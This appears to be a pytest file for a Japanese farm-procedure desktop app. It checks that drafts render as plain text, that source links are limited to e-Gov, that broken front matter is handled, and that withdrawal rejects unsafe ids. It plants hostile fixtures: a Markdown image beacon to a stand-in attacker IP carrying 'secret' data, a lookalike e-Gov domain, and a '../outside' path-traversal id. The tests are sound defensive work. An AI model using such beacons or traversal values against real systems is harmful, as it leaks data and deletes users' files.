"""手続きの画面と、話すの札（検-069、検-063 の 4 と 5）。

- 手続きの画面は、下書き（draft.md）を Markdown でなく素の文で出す。出典の並びは procedure.SOURCES の key の行だけ、
  押せる字の行き先は e-Gov 法令検索だけ（検-069）。
- ほかの人の記録の札は、前書きの壊れた md（YAML の誤り、KeyError）でも落ちずに素の文で出す（検-063 の 4）。
- 「公開した物」の取り下げは、id が公開の id の形でなければ、手元のファイルを消さない（検-063 の 5）。
"""

from __future__ import annotations

import asyncio

import flet as ft
import pytest
from test_app import FakePage, texts, walk

from seed import procedure
from seed.app import cards, talk
from seed.app.main import App
from seed.plugins import procedure as P
from seed.records import Line, Public

EVIL = "198.51.100.7"


@pytest.fixture(autouse=True)
def no_lookup(monkeypatch):
    from seed import lookup as L

    monkeypatch.setattr(L, "available", lambda: False)


@pytest.fixture
def app(seedfolder):
    a = App(FakePage(), str(seedfolder))
    a.lang = "ja"
    return a


def run(coro):
    return asyncio.run(coro)


# ---------------------------------------------------------------- 検-069 手続きの画面


def _draft_with_image(app, seedfolder):
    procedure.nochi_3jo(app.folder)
    path = seedfolder / "procedures" / procedure.SLUG / "draft.md"
    path.write_text(
        path.read_text(encoding="utf-8") + f"\n![x](http://{EVIL}/p.png?d=himitsu)\n", encoding="utf-8"
    )


def test_draft_is_plain_text_not_markdown(app, seedfolder):
    _draft_with_image(app, seedfolder)
    ctrls = P.build(app)
    nodes = [b for c in ctrls for b in walk(c)]
    assert not any(isinstance(b, ft.Markdown) for b in nodes)
    shown = [
        b for b in nodes if isinstance(b, ft.Text) and isinstance(b.value, str) and "applicant" in b.value
    ]
    assert shown and f"http://{EVIL}/p.png" in shown[0].value  # 字のまま見せる（絵にはしない）
    assert shown[0].font_family == "monospace"  # 公開の下書きと同じ theme.mono


def test_sources_only_known_keys_and_egov_links(app, seedfolder):
    procedure.nochi_3jo(app.folder)
    path = seedfolder / "procedures" / procedure.SLUG / "sources.md"
    path.write_text(
        path.read_text(encoding="utf-8")
        + f"\n- memo: 農地法（e-Gov） http://{EVIL}/nise\n"
        + f"- nochi_ho: にせの農地法 http://{EVIL}/nise2\n"
        + "- nochi_ho: 偽の上 https://laws.e-gov.go.jp.evil.test/x\n",
        encoding="utf-8",
    )
    got = P.sources(app.folder, procedure.SLUG)
    assert all(name != "農地法（e-Gov）" for name, _ in got)  # SOURCES に無い key の行は出さない
    assert all(not url or url.startswith("https://laws.e-gov.go.jp/") for _, url in got)
    assert ("にせの農地法", "") in got and ("偽の上", "") in got  # e-Gov でない行き先は押せない字に

    ctrls = P.build(app)
    spans = [sp for c in ctrls for b in walk(c) if isinstance(b, ft.Text) for sp in b.spans or []]
    assert spans and all(sp.url and sp.url.startswith("https://laws.e-gov.go.jp/") for sp in spans)
    words = " ".join(texts(ft.Column(ctrls)))
    assert "にせの農地法" in words and EVIL not in " ".join(str(sp.url) for sp in spans)


# ---------------------------------------------------------------- 検-063 の 4 ほかの人の記録の札


@pytest.mark.parametrize(
    "md",
    [
        "---\nid: [\n---\n本文",  # YAML の誤り
        "---\nid: x\n: :\n  - [\n---\n",
    ],
)
def test_record_card_broken_front_shows_plain(app, md):
    app.state["public_cache"] = {"x-1": ("ok", md)}
    rec = cards.card(app, "record:x-1")
    assert md in " ".join(texts(rec))


def test_record_card_key_error_shows_plain(app, monkeypatch):
    def bad(text):
        raise KeyError("days")

    monkeypatch.setattr(cards.Public, "parse", staticmethod(bad))
    app.state["public_cache"] = {"x-1": ("ok", "壊れた md")}
    assert "壊れた md" in " ".join(texts(cards.card(app, "record:x-1")))


# ---------------------------------------------------------------- 検-063 の 5 取り下げで消すファイル


def _withdraw(app):
    talk.add(app, card="published")
    v = talk.view(app)
    run(next(c for c in walk(v) if isinstance(c, ft.TextButton) and c.content == "取り下げる").on_click(None))
    v = talk.view(app)
    run(
        next(
            c for c in walk(v) if isinstance(c, ft.FilledButton) and c.content == "本当に取り下げる"
        ).on_click(None)
    )


def test_withdraw_does_not_delete_outside_file(app, seedfolder):
    pub = Public(id="../outside", place="徳島県", since="2026-11-05", name="見本", word="一言", language="ja")
    pub.days["2026-11-05"] = [Line("overall", "草が大半", 0.8)]
    (seedfolder / "public").mkdir(parents=True, exist_ok=True)
    pub.write(seedfolder / "public" / "a.md")
    outside = seedfolder / "outside.md"
    outside.write_text("本人の物", encoding="utf-8")
    calls = []

    async def call(method, *args):
        calls.append((method, *args))

    app.call = call
    _withdraw(app)
    assert outside.read_text(encoding="utf-8") == "本人の物"
    assert (seedfolder / "public" / "a.md").exists()


def test_withdraw_good_id_still_deletes(app, seedfolder):
    pub = Public(id="my-field", place="徳島県", since="2026-11-05", name="見本", word="一言", language="ja")
    pub.days["2026-11-05"] = [Line("overall", "草が大半", 0.8)]
    (seedfolder / "public").mkdir(parents=True, exist_ok=True)
    pub.write(seedfolder / "public" / "my-field.md")

    async def call(method, *args):
        return None

    app.call = call
    _withdraw(app)
    assert not (seedfolder / "public" / "my-field.md").exists()


# ---------------------------------------------------------------- 「公開した物」の札の、壊れた手元のファイル


@pytest.mark.parametrize("md", ["---\nid: [\n---\n本文", "---\nid: x\n: :\n  - [\n---\n"])
def test_published_card_skips_broken_local_file(app, seedfolder, md):
    """前書きの YAML が壊れた public/*.md が在っても、札は落ちず、そのファイルを一行の誤りにして、ほかを出す。"""
    pub = Public(id="my-field", place="徳島県", since="2026-11-05", name="見本", word="一言", language="ja")
    pub.days["2026-11-05"] = [Line("overall", "草が大半", 0.8)]
    (seedfolder / "public").mkdir(parents=True, exist_ok=True)
    pub.write(seedfolder / "public" / "my-field.md")
    (seedfolder / "public" / "broken.md").write_text(md, encoding="utf-8")
    words = " ".join(texts(cards.card(app, "published")))
    assert "my-field · 2026-11-05" in words and "broken.md" in words


def test_published_card_key_error_is_one_line(app, seedfolder, monkeypatch):
    (seedfolder / "public").mkdir(parents=True, exist_ok=True)
    (seedfolder / "public" / "a.md").write_text("x", encoding="utf-8")

    def bad(path):
        raise KeyError("days")

    monkeypatch.setattr(cards.Public, "read", staticmethod(bad))
    assert "a.md" in " ".join(texts(cards.card(app, "published")))
